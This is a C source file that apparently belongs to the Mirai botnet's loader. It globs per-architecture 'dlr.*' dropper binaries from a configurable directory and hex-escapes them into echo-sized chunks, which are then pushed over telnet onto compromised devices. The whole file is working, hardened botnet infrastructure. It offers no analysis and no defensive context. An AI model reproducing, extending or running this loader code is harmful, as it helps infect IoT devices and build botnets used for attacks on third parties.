#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <glob.h>
#include <limits.h>
#include "headers/includes.h"
#include "headers/binary.h"
#include "headers/telnet_info.h"

#ifndef PATH_MAX
#define PATH_MAX 4096
#endif

static int bin_list_len = 0;
static struct binary **bin_list = NULL;

static BOOL load(struct binary *bin, const char *fname);

static void free_binary(struct binary *bin)
{
    int i;

    if (bin == NULL)
        return;
    for (i = 0; i < bin->hex_payloads_len; i++)
        free(bin->hex_payloads[i]);
    free(bin->hex_payloads);
    free(bin);
}

BOOL binary_init(void)
{
    glob_t pglob;
    const char *bins_dir = getenv("MIRAI_LOADER_BINS_DIR");
    char pattern[PATH_MAX];
    int glob_ret, i;

    if (bins_dir == NULL || bins_dir[0] == '\0')
        bins_dir = MIRAI_LOADER_BINS_DIR;

    if (snprintf(pattern, sizeof(pattern), "%s/dlr.*", bins_dir) >= (int)sizeof(pattern))
    {
        fprintf(stderr, "Loader bins directory path is too long\n");
        return FALSE;
    }

    memset(&pglob, 0, sizeof(pglob));
    glob_ret = glob(pattern, GLOB_ERR, NULL, &pglob);
    if (glob_ret != 0)
    {
        if (glob_ret == GLOB_NOMATCH)
            fprintf(stderr, "No dropper binaries matched %s\n", pattern);
        else
            fprintf(stderr, "Failed to enumerate dropper binaries (%s)\n", pattern);
        globfree(&pglob);
        return FALSE;
    }

    for (i = 0; i < (int)pglob.gl_pathc; i++)
    {
        const char *path = pglob.gl_pathv[i];
        const char *base = strrchr(path, '/');
        const char *arch;
        struct binary *bin;
        struct binary **new_list;

        base = (base == NULL) ? path : base + 1;
        if (strncmp(base, "dlr.", 4) != 0)
            continue;
        arch = base + 4;
        if (!telnet_info_arch_valid(arch))
        {
            fprintf(stderr, "Skipping %s: unsupported arch name '%s'\n", path, arch);
            continue;
        }

        bin = calloc(1, sizeof(*bin));
        if (bin == NULL)
        {
            fprintf(stderr, "Out of memory loading dropper list\n");
            globfree(&pglob);
            return FALSE;
        }
        memcpy(bin->arch, arch, strlen(arch) + 1);

#ifdef DEBUG
        printf("(%d/%d) %s is loading...\n", i + 1, (int)pglob.gl_pathc, path);
#endif
        if (!load(bin, path))
        {
            fprintf(stderr, "Failed to load dropper binary %s\n", path);
            free_binary(bin);
            globfree(&pglob);
            return FALSE;
        }

        new_list = realloc(bin_list, ((size_t)bin_list_len + 1) * sizeof(*bin_list));
        if (new_list == NULL)
        {
            fprintf(stderr, "Out of memory growing dropper list\n");
            free_binary(bin);
            globfree(&pglob);
            return FALSE;
        }
        bin_list = new_list;
        bin_list[bin_list_len++] = bin;
    }

    globfree(&pglob);
    if (bin_list_len == 0)
    {
        fprintf(stderr, "No usable dropper binaries found in %s\n", bins_dir);
        return FALSE;
    }
    return TRUE;
}

struct binary *binary_get_by_arch(const char *arch)
{
    int i;

    if (arch == NULL)
        return NULL;
    for (i = 0; i < bin_list_len; i++)
    {
        if (strcmp(arch, bin_list[i]->arch) == 0)
            return bin_list[i];
    }

    return NULL;
}

static BOOL load(struct binary *bin, const char *fname)
{
    FILE *file;
    unsigned char rdbuf[BINARY_BYTES_PER_ECHOLINE];
    static const char hex[] = "0123456789abcdef";
    size_t n;

    file = fopen(fname, "rb");
    if (file == NULL)
    {
        fprintf(stderr, "Failed to open %s for parsing\n", fname);
        return FALSE;
    }

    while ((n = fread(rdbuf, 1, sizeof(rdbuf), file)) != 0)
    {
        char **new_payloads;
        char *encoded;
        size_t i;

        if (n > (SIZE_MAX - 1u) / 4u)
        {
            fclose(file);
            return FALSE;
        }
        new_payloads = realloc(bin->hex_payloads,
                               ((size_t)bin->hex_payloads_len + 1) * sizeof(*bin->hex_payloads));
        if (new_payloads == NULL)
        {
            fclose(file);
            return FALSE;
        }
        bin->hex_payloads = new_payloads;

        encoded = calloc(n * 4u + 1u, 1);
        if (encoded == NULL)
        {
            fclose(file);
            return FALSE;
        }

        for (i = 0; i < n; i++)
        {
            unsigned char c = rdbuf[i];

            encoded[i * 4u + 0u] = '\\';
            encoded[i * 4u + 1u] = 'x';
            encoded[i * 4u + 2u] = hex[c >> 4];
            encoded[i * 4u + 3u] = hex[c & 0x0f];
        }
        encoded[n * 4u] = '\0';
        bin->hex_payloads[bin->hex_payloads_len++] = encoded;
    }

    if (ferror(file))
    {
        fprintf(stderr, "Read error while loading %s\n", fname);
        fclose(file);
        return FALSE;
    }

    fclose(file);
    return TRUE;
}
